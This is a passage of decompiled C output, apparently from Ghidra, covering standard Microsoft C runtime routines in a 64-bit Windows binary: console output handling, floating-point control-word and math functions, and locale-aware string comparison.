  *(undefined4 *)(param_1 + 3) = 0xffffffff;
  *param_1 = 0;
  param_1[1] = 0;
  *(undefined4 *)(param_1 + 2) = 0;
  *(undefined8 *)((longlong)param_1 + 0x1c) = 0;
  param_1[5] = 0;
  LOCK();
  uVar1 = *(undefined4 *)((longlong)param_1 + 0x14);
  *(undefined4 *)((longlong)param_1 + 0x14) = 0;
  UNLOCK();
  return uVar1;
}


// Function: __dcrt_lowio_ensure_console_output_initialized

/* Library Function - Single Match
    __dcrt_lowio_ensure_console_output_initialized
   
   Libraries: Visual Studio 2017 Debug, Visual Studio 2017 Release, Visual Studio 2019 Debug, Visual
   Studio 2019 Release */

bool __dcrt_lowio_ensure_console_output_initialized(void)

{
  if (DAT_14004baa0 == (HANDLE)0xfffffffffffffffe) {
    DAT_14004baa0 = CreateFileW(L"CONOUT$",0x40000000,3,(LPSECURITY_ATTRIBUTES)0x0,3,0,(HANDLE)0x0);
  }
  return DAT_14004baa0 != (HANDLE)0xffffffffffffffff;
}


// Function: FUN_14001b418

void FUN_14001b418(void)

{
  if (DAT_14004baa0 < (HANDLE)0xfffffffffffffffe) {
    CloseHandle(DAT_14004baa0);
  }
  return;
}


// Function: __dcrt_write_console

/* Library Function - Single Match
    __dcrt_write_console
   
   Libraries: Visual Studio 2017 Debug, Visual Studio 2017 Release, Visual Studio 2019 Debug, Visual
   Studio 2019 Release */

BOOL __dcrt_write_console(void *param_1,DWORD param_2,LPDWORD param_3)

{
  BOOL BVar1;
  DWORD DVar2;
  
  BVar1 = WriteConsoleW(DAT_14004baa0,param_1,param_2,param_3,(LPVOID)0x0);
  if (BVar1 == 0) {
    DVar2 = GetLastError();
    if (DVar2 == 6) {
      if (DAT_14004baa0 < (HANDLE)0xfffffffffffffffe) {
        CloseHandle(DAT_14004baa0);
      }
      DAT_14004baa0 =
           CreateFileW(L"CONOUT$",0x40000000,3,(LPSECURITY_ATTRIBUTES)0x0,3,0,(HANDLE)0x0);
      BVar1 = WriteConsoleW(DAT_14004baa0,param_1,param_2,param_3,(LPVOID)0x0);
    }
  }
  return BVar1;
}


// Function: FUN_14001b500

undefined8 FUN_14001b500(uint *param_1,uint param_2,uint param_3)

{
  __acrt_ptd *p_Var1;
  uint uVar2;
  
  uVar2 = param_3 & 0xfff7ffff;
  if ((param_2 & uVar2 & 0xfcf0fce0) != 0) {
    if (param_1 != (uint *)0x0) {
      uVar2 = thunk_FUN_14001c6e0(0,0);
      *param_1 = uVar2;
    }
    p_Var1 = FUN_14000f0a0();
    *(undefined4 *)p_Var1 = 0x16;
    FUN_14000eef8();
    return 0x16;
  }
  if (param_1 != (uint *)0x0) {
    uVar2 = thunk_FUN_14001c6e0(param_2,uVar2);
    *param_1 = uVar2;
    return 0;
  }
  thunk_FUN_14001c6e0(param_2,uVar2);
  return 0;
}


// Function: FUN_14001b570

undefined8 FUN_14001b570(uint *param_1)

{
  uint uVar1;
  
  uVar1 = FUN_14001bcf0();
  *param_1 = uVar1;
  uVar1 = FUN_14001bdd0();
  param_1[1] = uVar1;
  return 0;
}


// Function: FUN_14001b590

bool FUN_14001b590(uint *param_1)

{
  undefined8 uVar1;
  uint local_res8 [2];
  
  FUN_14001be30(*param_1);
  FUN_14001bf60(param_1[1]);
  local_res8[0] = 0;
  local_res8[1] = 0;
  uVar1 = FUN_14001b570(local_res8);
  if (((int)uVar1 == 0) && (*param_1 == local_res8[0])) {
    return param_1[1] != local_res8[1];
  }
  return true;
}


// Function: FUN_14001b600

undefined8 FUN_14001b600(ulonglong *param_1)

{
  ulonglong uVar1;
  bool bVar2;
  undefined8 uVar3;
  undefined7 extraout_var;
  ulonglong local_res10 [3];
  
  local_res10[0] = 0;
  uVar3 = FUN_14001b570((uint *)local_res10);
  uVar1 = local_res10[0];
  if ((int)uVar3 == 0) {
    local_res10[0] = local_res10[0] | 0x1f;
    *param_1 = uVar1;
    bVar2 = FUN_14001b590((uint *)local_res10);
    if ((int)CONCAT71(extraout_var,bVar2) == 0) {
      FUN_14001c660();
      return 0;
    }
  }
  return 1;
}


// Function: FUN_14001b660

double FUN_14001b660(void)

{
  double dVar1;
  double dVar2;
  ulonglong uVar3;
  double dVar4;
  undefined1 in_XMM0 [16];
  undefined1 auVar5 [16];
  
  dVar4 = in_XMM0._0_8_;
  if (1 < DAT_14004b0a8) {
    auVar5 = roundsd(in_XMM0,in_XMM0,10);
    return auVar5._0_8_;
  }
  dVar1 = ABS(dVar4);
  uVar3 = (ulonglong)dVar1 >> 0x34;
  dVar2 = dVar4;
  if (uVar3 < 0x433) {
    if (uVar3 < 0x3ff) {
      if (dVar1 != 0.0) {
        if (dVar4 != dVar1) {
          return -0.0;
        }
        return DAT_140025c98;
      }
    }
    else {
      dVar2 = (double)(~((1L << (0x33U - (char)uVar3 & 0x3f)) - 1U) & (ulonglong)dVar4);
      if ((dVar4 == dVar1) && (dVar2 != dVar4)) {
        dVar2 = dVar2 + DAT_140025c98;
      }
    }
  }
  else if (0x7ff0000000000000 < (ulonglong)dVar1) {
    dVar4 = (double)FUN_14001cbd0((ulonglong)dVar4);
    return dVar4;
  }
  return dVar2;
}


// Function: FUN_14001b730

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

double FUN_14001b730(void)

{
  undefined1 auVar1 [16];
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined1 auVar5 [16];
  undefined1 auVar6 [16];
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  undefined1 auVar10 [16];
  undefined1 auVar11 [16];
  undefined1 auVar12 [16];
  ulonglong uVar13;
  ulonglong uVar14;
  double dVar15;
  undefined1 auVar16 [16];
  undefined1 auVar17 [16];
  undefined1 auVar18 [16];
  undefined1 auVar19 [16];
  undefined1 in_ZMM0 [64];
  double dVar20;
  undefined1 auVar21 [16];
  undefined1 auVar22 [16];
  double dVar23;
  double dVar24;
  undefined1 auVar25 [16];
  double dVar26;
  undefined1 auVar27 [16];
  undefined1 auVar28 [16];
  undefined1 auVar29 [16];
  undefined1 auVar30 [16];
  undefined1 auVar31 [16];
  undefined1 auVar32 [16];
  undefined1 auVar33 [16];
  undefined1 auVar34 [16];
  undefined1 auVar35 [16];
  undefined1 auVar36 [16];
  double dVar37;
  
  dVar15 = in_ZMM0._0_8_;
  auVar16 = in_ZMM0._0_16_;
  if (DAT_14004cc28 == 0) {
    if ((double)((ulonglong)dVar15 & (ulonglong)DAT_140025cb0) == DAT_140025cb0) {
      if (dVar15 == DAT_140025cb0) {
        return dVar15;
      }
      if (dVar15 != DAT_140025ca0) {
        return (double)((ulonglong)dVar15 | _DAT_140025cd0);
      }
    }
    else {
      dVar37 = (double)(int)(((ulonglong)dVar15 >> 0x34) - _DAT_140025ce0);
      if (0.0 < dVar15) {
        dVar23 = (double)((ulonglong)dVar15 & (ulonglong)DAT_140025d00);
        dVar20 = dVar15;
        if (dVar37 == DAT_140025e20) {
          dVar37 = (double)((ulonglong)dVar23 | (ulonglong)DAT_140025d90) - DAT_140025d90;
          dVar20 = (double)((ulonglong)dVar37 & (ulonglong)DAT_140025d00);
          dVar37 = (double)(int)((uint)((ulonglong)dVar37 >> 0x34) - _DAT_140025e30);
          dVar23 = dVar20;
        }
        uVar13 = ((ulonglong)dVar20 & _DAT_140025d10) + ((ulonglong)dVar20 & _DAT_140025d20) * 2;
        if ((double)((ulonglong)(dVar15 - DAT_140025d90) & _DAT_140025e80) < DAT_140025e40) {
          dVar15 = dVar15 - DAT_140025d90;
          dVar37 = dVar15 / (DAT_140025d80 + dVar15);
          dVar20 = dVar37 + dVar37;
          dVar23 = dVar20 * dVar20;
          dVar24 = dVar23 * dVar20;
          dVar26 = (double)((ulonglong)dVar15 & (ulonglong)DAT_140025ed0);
          dVar15 = (((DAT_140025ea0 * dVar23 + DAT_140025e90) * dVar24 +
                    (DAT_140025ec0 * dVar23 + DAT_140025eb0) * dVar24 * dVar24 * dVar20) -
                   dVar15 * dVar37) + (dVar15 - dVar26);
          return dVar26 * DAT_140025d50 + dVar15 * DAT_140025d50 + dVar15 * DAT_140025d40 +
                 dVar26 * DAT_140025d40;
        }
        uVar14 = uVar13 >> 0x2c;
        dVar20 = ((double)(uVar13 | DAT_140025da0) - (double)((ulonglong)dVar23 | DAT_140025da0)) *
                 *(double *)(&DAT_140026f50 + uVar14 * 8);
        dVar15 = dVar20 * dVar20;
        return *(double *)(&DAT_140025f30 + uVar14 * 8) + DAT_140025d60 * dVar37 +
               *(double *)(&DAT_140026740 + uVar14 * 8) +
               (DAT_140025d70 * dVar37 -
               ((DAT_140025de0 * dVar20 + _DAT_140025dd0) * dVar15 + dVar20 +
               ((DAT_140025e10 * dVar20 + DAT_140025e00) * dVar20 + DAT_140025df0) * dVar15 * dVar15
               ) * DAT_140025d30);
      }
      if (dVar15 == 0.0) {
        dVar15 = (double)FUN_14001ccc0(dVar15,DAT_140025ca0,DAT_140025ee0);
        return dVar15;
      }
    }
    dVar15 = (double)FUN_14001ccc0(dVar15,DAT_140025cc0,DAT_140025ee4);
    return dVar15;
  }
  auVar27 = vpsrlq_avx(auVar16,0x34);
  auVar36._8_8_ = _UNK_140025ce8;
  auVar36._0_8_ = _DAT_140025ce0;
  auVar36 = vpsubq_avx(auVar27,auVar36);
  auVar36 = vcvtdq2pd_avx(auVar36);
  auVar27._8_8_ = _UNK_140025cb8;
  auVar27._0_8_ = DAT_140025cb0;
  auVar27 = vpand_avx(auVar16,auVar27);
  if (auVar27._0_8_ == DAT_140025cb0) {
    if (dVar15 != DAT_140025cb0) {
      if (dVar15 == DAT_140025ca0) goto LAB_14001bc80;
      dVar15 = (double)FUN_14001ccc0(dVar15,(ulonglong)dVar15 | _DAT_140025cd0,DAT_140025ee8);
    }
    return dVar15;
  }
  if (0.0 < dVar15) {
    auVar27 = vpand_avx(auVar16,_DAT_140025d00);
    if (auVar36._0_8_ == DAT_140025e20) {
      auVar16._8_8_ = _UNK_140025d98;
      auVar16._0_8_ = DAT_140025d90;
      auVar16 = vpor_avx(auVar27,auVar16);
      auVar28._8_8_ = 0;
      auVar28._0_8_ = auVar16._0_8_ - DAT_140025d90;
      auVar36 = vpsrlq_avx(auVar28,0x34);
      auVar16 = vpand_avx(auVar28,_DAT_140025d00);
      auVar7._4_12_ = _UNK_140025e34;
      auVar7._0_4_ = _DAT_140025e30;
      auVar36 = vpsubd_avx(auVar36,auVar7);
      auVar36 = vcvtdq2pd_avx(auVar36);
      auVar27 = auVar16;
    }
    auVar8._8_8_ = _UNK_140025d18;
    auVar8._0_8_ = _DAT_140025d10;
    auVar7 = vpand_avx(auVar16,auVar8);
    auVar9._8_8_ = _UNK_140025d28;
    auVar9._0_8_ = _DAT_140025d20;
    auVar28 = vpand_avx(auVar16,auVar9);
    auVar28 = vpsllq_avx(auVar28,1);
    auVar7 = vpaddq_avx(auVar28,auVar7);
    auVar30._8_8_ = 0;
    auVar30._0_8_ = dVar15 - DAT_140025d90;
    auVar12._8_8_ = _UNK_140025e88;
    auVar12._0_8_ = _DAT_140025e80;
    auVar28 = vpand_avx(auVar30,auVar12);
    if (auVar28._0_8_ < DAT_140025e40) {
      dVar20 = auVar16._0_8_ - DAT_140025d90;
      dVar23 = dVar20 / (DAT_140025d80 + dVar20);
      auVar32._8_8_ = 0;
      auVar32._0_8_ = DAT_140025ea0;
      auVar35._8_8_ = 0;
      auVar35._0_8_ = DAT_140025ec0;
      dVar15 = dVar23 + dVar23;
      auVar5._8_8_ = 0;
      auVar5._0_8_ = DAT_140025e90;
      auVar25._8_8_ = 0;
      auVar25._0_8_ = dVar15 * dVar15;
      auVar36 = vfmadd213sd_fma(auVar32,auVar25,auVar5);
      auVar6._8_8_ = 0;
      auVar6._0_8_ = DAT_140025eb0;
      auVar27 = vfmadd213sd_fma(auVar35,auVar25,auVar6);
      dVar37 = dVar15 * dVar15 * dVar15;
      auVar19._8_8_ = 0;
      auVar19._0_8_ = dVar20;
      auVar16 = vpand_avx(auVar19,_DAT_140025ed0);
      dVar24 = auVar16._0_8_;
      dVar15 = ((auVar36._0_8_ * dVar37 + auVar27._0_8_ * dVar37 * dVar37 * dVar15) -
               dVar20 * dVar23) + (dVar20 - dVar24);
      return dVar24 * DAT_140025d50 + dVar15 * DAT_140025d50 + dVar15 * DAT_140025d40 +
             dVar24 * DAT_140025d40;
    }
    uVar13 = auVar7._0_8_ >> 0x2c;
    auVar10._8_8_ = _UNK_140025da8;
    auVar10._0_8_ = DAT_140025da0;
    auVar16 = vpor_avx(auVar27,auVar10);
    auVar11._8_8_ = _UNK_140025da8;
    auVar11._0_8_ = DAT_140025da0;
    auVar27 = vpor_avx(auVar7,auVar11);
    dVar15 = (auVar27._0_8_ - auVar16._0_8_) * *(double *)(&DAT_140026f50 + uVar13 * 8);
    dVar37 = dVar15 * dVar15;
    auVar29._8_8_ = 0;
    auVar29._0_8_ = DAT_140025e10;
    auVar33._8_8_ = 0;
    auVar33._0_8_ = DAT_140025de0;
    auVar1._8_8_ = 0;
    auVar1._0_8_ = DAT_140025e00;
    auVar21._8_8_ = 0;
    auVar21._0_8_ = dVar15;
    auVar16 = vfmadd213sd_fma(auVar29,auVar21,auVar1);
    auVar2._8_8_ = 0;
    auVar2._0_8_ = DAT_140025da0;
    auVar27 = vfmadd213sd_fma(auVar33,auVar21,auVar2);
    auVar3._8_8_ = 0;
    auVar3._0_8_ = DAT_140025df0;
    auVar16 = vfmadd213sd_fma(auVar16,auVar21,auVar3);
    auVar17._8_8_ = 0;
    auVar17._0_8_ = dVar37;
    auVar27 = vfmadd231sd_fma(auVar21,auVar27,auVar17);
    auVar31._8_8_ = 0;
    auVar31._0_8_ = dVar37 * dVar37;
    auVar16 = vfmadd231sd_fma(auVar27,auVar16,auVar31);
    auVar34._8_8_ = 0;
    auVar34._0_8_ = DAT_140025d70;
    auVar22._8_8_ = 0;
    auVar22._0_8_ = auVar16._0_8_ * DAT_140025d30;
    auVar27 = vfmsub213sd_fma(auVar34,auVar36,auVar22);
    auVar4._8_8_ = 0;
    auVar4._0_8_ = DAT_140025d60;
    auVar18._8_8_ = 0;
    auVar18._0_8_ = *(ulonglong *)(&DAT_140025f30 + uVar13 * 8);
    auVar16 = vfmadd231sd_fma(auVar18,auVar36,auVar4);
    return auVar16._0_8_ + *(double *)(&DAT_140026740 + uVar13 * 8) + auVar27._0_8_;
  }
  if (dVar15 == 0.0) {
    dVar15 = (double)FUN_14001ccc0(dVar15,DAT_140025ca0,DAT_140025ee0);
    return dVar15;
  }
LAB_14001bc80:
  dVar15 = (double)FUN_14001ccc0(dVar15,DAT_140025cc0,DAT_140025ee4);
  return dVar15;
}


// Function: FUN_14001bce0

uint FUN_14001bce0(uint param_1)

{
  return param_1 & 0x300;
}


// Function: FUN_14001bcf0

uint FUN_14001bcf0(void)

{
  ushort uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  
  uVar1 = (ushort)MXCSR & 0x8040;
  if (uVar1 == 0x8000) {
    uVar4 = 0xc00;
  }
  else if (uVar1 == 0x40) {
    uVar4 = 0x800;
  }
  else {
    uVar4 = 0;
    if (uVar1 == 0x8040) {
      uVar4 = 0x400;
    }
  }
  uVar2 = MXCSR & 0x6000;
  if (uVar2 == 0) {
    uVar3 = 0;
  }
  else if (uVar2 == 0x2000) {
    uVar3 = 0x100;
  }
  else if (uVar2 == 0x4000) {
    uVar3 = 0x200;
  }
  else {
    uVar3 = 0x300;
    if (uVar2 != 0x6000) {
      uVar3 = 0;
    }
  }
  uVar4 = ((((MXCSR >> 2 & 0x400 | MXCSR & 0x800) >> 2 | MXCSR & 0x400) >> 2 | MXCSR & 0x200) >> 3 |
          MXCSR & 0x180) >> 3 | uVar4 | uVar3;
  return (uVar3 | uVar4 * 4) << 0x16 | uVar4;
}


// Function: FUN_14001bdd0

uint FUN_14001bdd0(void)

{
  uint uVar1;
  
  uVar1 = (((MXCSR & 0x3f) >> 2 & 8 | MXCSR & 0x10) >> 2 | MXCSR & 8) >> 1 |
          ((MXCSR & 2) << 3 | MXCSR & 4) * 2 | (MXCSR & 1) << 4;
  return uVar1 << 0x18 | uVar1;
}


// Function: FUN_14001be30

void FUN_14001be30(uint param_1)

{
  ushort uVar1;
  uint uVar2;
  ushort uVar3;
  uint uVar4;
  uint uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  
  uVar5 = param_1 >> 0x18;
  uVar2 = param_1 >> 0x16 & 0x300;
  uVar4 = param_1 & 0xc00;
  uVar9 = 0;
  uVar7 = 0x400;
  uVar11 = 0x800;
  if (uVar4 == 0x400) {
    uVar9 = 0x8040;
  }
  else if (uVar4 == 0x800) {
    uVar9 = 0x40;
  }
  else if (uVar4 == 0xc00) {
    uVar9 = 0x8000;
  }
  uVar6 = 0x100;
  uVar10 = 0x200;
  if (uVar2 != 0) {
    if (uVar2 == 0x100) {
      uVar8 = 0x2000;
      goto LAB_14001becf;
    }
    if (uVar2 == 0x200) {
      uVar8 = 0x4000;
      goto LAB_14001becf;
    }
    if (uVar2 == 0x300) {
      uVar8 = 0x6000;
      goto LAB_14001becf;
    }
  }
  uVar8 = 0;
LAB_14001becf:
  if ((uVar5 & 1) == 0) {
    uVar3 = 0;
  }
  else {
    uVar3 = 0x1000;
  }
  if ((uVar5 & 2) == 0) {
    uVar11 = 0;
  }
  if ((uVar5 & 4) == 0) {
    uVar7 = 0;
  }
  if ((uVar5 & 8) == 0) {
    uVar10 = 0;
  }
  if ((uVar5 & 0x10) == 0) {
    uVar1 = 0;
  }
  else {
    uVar1 = 0x80;
  }
  if ((uVar5 & 0x20) == 0) {
    uVar6 = 0;
  }
  MXCSR = MXCSR & 0xffff003f |
          (uint)(ushort)(uVar8 | uVar3 | uVar11 | uVar7 | uVar10 | uVar1 | uVar6 | uVar9);
  return;
}


// Function: FUN_14001bf60

void FUN_14001bf60(uint param_1)

{
  uint uVar1;
  uint uVar2;
  bool bVar3;
  
  uVar2 = param_1 >> 0x18;
  bVar3 = ((uVar2 & 0x3f) >> 4 & 1) != 0;
  uVar1 = (uint)bVar3;
  MXCSR = MXCSR & 0xffffffc0 |
          -(uint)((uVar2 & 1) != 0) & 0x20 | -(uint)((uVar2 & 2) != 0) & 0x10 |
          -(uint)((uVar2 & 4) != 0) & 8 | -(uint)((uVar2 & 8) != 0) & 4 | uVar1 |
          (uVar1 - bVar3) - (uint)((uVar2 & 0x20) != 0) & 2;
  return;
}


// Function: FUN_14001bfe0

undefined8 FUN_14001bfe0(longlong param_1,longlong param_2,ulonglong param_3)

{
  __acrt_ptd *p_Var1;
  
  if (((param_1 == 0) || (param_2 == 0)) || (0x7fffffff < param_3)) {
    p_Var1 = FUN_14000f0a0();
    *(undefined4 *)p_Var1 = 0x16;
    FUN_14000eef8();
  }
  return 0x7fffffff;
}


// Function: FUN_14001c020

ulonglong FUN_14001c020(byte *param_1,byte *param_2,ulonglong param_3)

{
  byte bVar1;
  byte bVar2;
  int iVar3;
  ulonglong uVar4;
  undefined4 extraout_var;
  uint uVar5;
  uint uVar6;
  
  if (DAT_14004c410 != 0) {
    iVar3 = FUN_14001c0b0(param_1,param_2,param_3,(undefined8 *)0x0);
    return CONCAT44(extraout_var,iVar3);
  }
  if (((param_1 != (byte *)0x0) && (param_2 != (byte *)0x0)) && (param_3 < 0x80000000)) {
    if (param_3 == 0) {
      return 0;
    }
    while( true ) {
      bVar1 = *param_1;
      uVar5 = (uint)bVar1;
      param_1 = param_1 + 1;
      bVar2 = *param_2;
      uVar6 = (uint)bVar2;
      param_2 = param_2 + 1;
      if ((uint)bVar1 != (uint)bVar2) {
        uVar5 = bVar1 + 0x20;
        if (0x19 < bVar1 - 0x41) {
          uVar5 = (uint)bVar1;
        }
        if (bVar2 - 0x41 < 0x1a) {
          uVar6 = bVar2 + 0x20;
        }
      }
      uVar4 = (ulonglong)(uVar5 - uVar6);
      if ((uVar5 - uVar6 != 0) || (uVar5 == 0)) break;
      param_3 = param_3 - 1;
      if (param_3 == 0) {
        return uVar4;
      }
    }
    return uVar4;
  }
  uVar4 = FUN_14001bfe0((longlong)param_1,(longlong)param_2,param_3);
  return uVar4;
}


// Function: FUN_14001c0b0

int FUN_14001c0b0(byte *param_1,byte *param_2,ulonglong param_3,undefined8 *param_4)

{
  byte bVar1;
  int iVar2;
  __acrt_ptd *p_Var3;
  longlong local_28;
  undefined *local_20;
  longlong lStack_18;
  char local_10;
  
  if (((param_1 == (byte *)0x0) || (param_2 == (byte *)0x0)) || (0x7fffffff < param_3)) {
    p_Var3 = FUN_14000f0a0();
    *(undefined4 *)p_Var3 = 0x16;
    FUN_14000eef8();
    return 0x7fffffff;
  }
  if (param_3 == 0) {
    return 0;
  }
  local_10 = '\0';
  if (param_4 == (undefined8 *)0x0) {
    if (DAT_14004c410 == 0) {
      local_20 = PTR_PTR_14004b398;
      local_10 = '\0';
    }
    else {
      local_28 = FUN_140010d6c();
      local_20 = *(undefined **)(local_28 + 0x90);
      lStack_18 = *(longlong *)(local_28 + 0x88);
      __acrt_update_locale_info(local_28,(longlong *)&local_20);
      FUN_140010fec(local_28,&lStack_18);
      if ((*(uint *)(local_28 + 0x3a8) & 2) == 0) {
        local_10 = '\x01';
        *(uint *)(local_28 + 0x3a8) = *(uint *)(local_28 + 0x3a8) | 2;
      }
    }
  }
  else {
    local_20 = (undefined *)*param_4;
    local_10 = '\0';
  }
  do {
    bVar1 = *param_1;
    param_1 = param_1 + 1;
    bVar1 = *(byte *)((ulonglong)bVar1 + *(longlong *)(local_20 + 0x110));
    iVar2 = (uint)bVar1 - (uint)*(byte *)((ulonglong)*param_2 + *(longlong *)(local_20 + 0x110));
    if ((iVar2 != 0) || (bVar1 == 0)) break;
    param_3 = param_3 - 1;
    param_2 = param_2 + 1;
  } while (param_3 != 0);
  if (local_10 != '\0') {
    *(uint *)(local_28 + 0x3a8) = *(uint *)(local_28 + 0x3a8) & 0xfffffffd;
  }
  return iVar2;
}


// Function: FUN_14001c20c

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */
/* WARNING: Function: __chkstk replaced with injection: alloca_probe */

undefined4
FUN_14001c20c(longlong *param_1,ushort *param_2,uint param_3,byte *param_4,int param_5,byte *param_6
             ,int param_7,uint param_8)

{
  int *piVar1;
  longlong lVar2;
  uint uVar3;
  ushort *puVar4;
  undefined1 *puVar5;
  BOOL BVar6;
  uint uVar7;
  int iVar8;
  int iVar9;
  undefined4 uVar10;
  size_t sVar11;
  BYTE *pBVar12;
  ulonglong uVar13;
  undefined4 *puVar14;
  ulonglong uVar15;
  PCNZWCH pWVar16;
  undefined1 *puVar17;
  undefined1 *puVar18;
  undefined1 *puVar19;
  undefined4 *puVar20;
  undefined1 auStack_d8 [32];
  undefined8 local_b8;
  undefined4 local_b0;
  uint local_88 [2];
  byte *local_80;
  ushort *local_78;
  _cpinfo local_70;
  ulonglong local_58;
  
  puVar17 = auStack_d8;
  puVar18 = auStack_d8;
  puVar19 = auStack_d8;
  local_58 = DAT_14004b040 ^ (ulonglong)local_88;
  local_80 = param_6;
  local_88[0] = param_3;
  local_78 = param_2;
  if (param_5 < 1) {
    puVar5 = auStack_d8;
    if (-2 < param_5) goto LAB_14001c273;
    goto LAB_14001c575;
  }
  sVar11 = __strncnt((char *)param_4,(longlong)param_5);
  param_5 = (int)sVar11;
LAB_14001c273:
  if (param_7 < 1) {
    puVar5 = auStack_d8;
    if (param_7 < -1) goto LAB_14001c575;
  }
  else {
    sVar11 = __strncnt((char *)param_6,(longlong)param_7);
    param_7 = (int)sVar11;
  }
  if (param_8 == 0) {
    param_8 = *(uint *)(*param_1 + 0xc);
  }
  if ((param_5 == 0) || (param_7 == 0)) {
    local_70.LeadByte[10] = '\0';
    local_70.LeadByte[0xb] = '\0';
    local_70._18_2_ = 0;
    local_70.MaxCharSize = 0;
    local_70.DefaultChar[0] = '\0';
    local_70.DefaultChar[1] = '\0';
    local_70.LeadByte[0] = '\0';
    local_70.LeadByte[1] = '\0';
    local_70.LeadByte[2] = '\0';
    local_70.LeadByte[3] = '\0';
    local_70.LeadByte[4] = '\0';
    local_70.LeadByte[5] = '\0';
    local_70.LeadByte[6] = '\0';
    local_70.LeadByte[7] = '\0';
    local_70.LeadByte[8] = '\0';
    local_70.LeadByte[9] = '\0';
    if (param_5 == param_7) {
LAB_14001c594:
      uVar10 = 2;
      puVar19 = auStack_d8;
      goto LAB_14001c577;
    }
    if (param_7 < 2) {
      if (param_5 < 2) {
        BVar6 = GetCPInfo(param_8,&local_70);
        puVar5 = auStack_d8;
        if (BVar6 == 0) goto LAB_14001c575;
        if (param_5 < 1) {
          if (param_7 < 1) goto LAB_14001c368;
          if (1 < local_70.MaxCharSize) {
            pBVar12 = local_70.LeadByte;
            while ((local_70.LeadByte[0] != 0 && (pBVar12[1] != 0))) {
              if ((*pBVar12 <= *param_6) && (*param_6 <= pBVar12[1])) goto LAB_14001c594;
              pBVar12 = pBVar12 + 2;
              local_70.LeadByte[0] = *pBVar12;
            }
          }
          goto LAB_14001c35e;
        }
        if (1 < local_70.MaxCharSize) {
          pBVar12 = local_70.LeadByte;
          while ((local_70.LeadByte[0] != 0 && (pBVar12[1] != 0))) {
            if ((*pBVar12 <= *param_4) && (*param_4 <= pBVar12[1])) goto LAB_14001c594;
            pBVar12 = pBVar12 + 2;
            local_70.LeadByte[0] = *pBVar12;
          }
        }
      }
      uVar10 = 3;
      puVar19 = auStack_d8;
    }
    else {
LAB_14001c35e:
      uVar10 = 1;
    }
    goto LAB_14001c577;
  }
LAB_14001c368:
  local_b0 = 0;
  local_b8 = 0;
  uVar7 = FUN_14001516c(param_8,9);
  puVar5 = auStack_d8;
  if ((uVar7 != 0) &&
     (uVar15 = (longlong)(int)uVar7 * 2 + 0x10,
     uVar15 = -(ulonglong)((ulonglong)((longlong)(int)uVar7 * 2) < uVar15) & uVar15,
     puVar5 = auStack_d8, uVar15 != 0)) {
    if (uVar15 < 0x401) {
      uVar13 = uVar15 + 0xf;
      if (uVar13 <= uVar15) {
        uVar13 = 0xffffffffffffff0;
      }
      lVar2 = -(uVar13 & 0xfffffffffffffff0);
      puVar17 = auStack_d8 + lVar2;
      puVar14 = (undefined4 *)((longlong)local_88 + lVar2);
      puVar5 = auStack_d8 + lVar2;
      if (puVar14 == (undefined4 *)0x0) goto LAB_14001c575;
      *puVar14 = 0xcccc;
LAB_14001c400:
      pWVar16 = (PCNZWCH)(puVar14 + 4);
      puVar18 = puVar17;
    }
    else {
      puVar14 = _malloc_base(uVar15);
      pWVar16 = (PCNZWCH)0x0;
      if (puVar14 != (undefined4 *)0x0) {
        *puVar14 = 0xdddd;
        goto LAB_14001c400;
      }
    }
    puVar5 = puVar18;
    if (pWVar16 != (PCNZWCH)0x0) {
      *(uint *)(puVar18 + 0x28) = uVar7;
      *(PCNZWCH *)(puVar18 + 0x20) = pWVar16;
      *(undefined8 *)(puVar18 + -8) = 0x14001c42a;
      iVar8 = FUN_14001516c(param_8,1);
      puVar19 = puVar18;
      if (iVar8 == 0) {
LAB_14001c564:
        iVar8 = *(int *)(pWVar16 + -8);
      }
      else {
        *(undefined4 *)(puVar18 + 0x28) = 0;
        *(undefined8 *)(puVar18 + 0x20) = 0;
        *(undefined8 *)(puVar18 + -8) = 0x14001c450;
        iVar8 = FUN_14001516c(param_8,9);
        if ((iVar8 == 0) ||
           (uVar15 = (longlong)iVar8 * 2 + 0x10,
           uVar15 = -(ulonglong)((ulonglong)((longlong)iVar8 * 2) < uVar15) & uVar15, uVar15 == 0))
        goto LAB_14001c564;
        if (uVar15 < 0x401) {
          uVar13 = uVar15 + 0xf;
          if (uVar13 <= uVar15) {
            uVar13 = 0xffffffffffffff0;
          }
          *(undefined8 *)(puVar18 + -8) = 0x14001c499;
          lVar2 = -(uVar13 & 0xfffffffffffffff0);
          puVar19 = puVar18 + lVar2;
          puVar14 = (undefined4 *)(puVar18 + lVar2 + 0x50);
          if (puVar14 == (undefined4 *)0x0) goto LAB_14001c564;
          *puVar14 = 0xcccc;
          puVar18 = puVar18 + lVar2;
LAB_14001c4c5:
          puVar20 = puVar14 + 4;
          puVar19 = puVar18;
        }
        else {
          *(undefined8 *)(puVar18 + -8) = 0x14001c4b7;
          puVar14 = _malloc_base(uVar15);
          puVar20 = (undefined4 *)0x0;
          if (puVar14 != (undefined4 *)0x0) {
            *puVar14 = 0xdddd;
            goto LAB_14001c4c5;
          }
        }
        if (puVar20 == (undefined4 *)0x0) goto LAB_14001c564;
        piVar1 = puVar20 + -4;
        *(int *)(puVar19 + 0x28) = iVar8;
        *(undefined4 **)(puVar19 + 0x20) = puVar20;
        *(undefined8 *)(puVar19 + -8) = 0x14001c4f4;
        iVar9 = FUN_14001516c(param_8,1);
        uVar3 = local_88[0];
        if (iVar9 != 0) {
          *(undefined8 *)(puVar19 + 0x40) = 0;
          *(undefined8 *)(puVar19 + 0x38) = 0;
          *(undefined8 *)(puVar19 + 0x30) = 0;
          puVar4 = local_78;
          *(int *)(puVar19 + 0x28) = iVar8;
          *(undefined4 **)(puVar19 + 0x20) = puVar20;
          *(undefined8 *)(puVar19 + -8) = 0x14001c53f;
          uVar10 = FUN_14000f43c(puVar4,uVar3,pWVar16,uVar7,*(PCNZWCH *)(puVar19 + 0x20),
                                 *(int *)(puVar19 + 0x28),*(undefined8 *)(puVar19 + 0x30),
                                 *(undefined8 *)(puVar19 + 0x38),*(undefined8 *)(puVar19 + 0x40));
          if (*piVar1 == 0xdddd) {
            *(undefined8 *)(puVar19 + -8) = 0x14001c553;
            FUN_14000f150(piVar1);
          }
          if (*(int *)(pWVar16 + -8) == 0xdddd) {
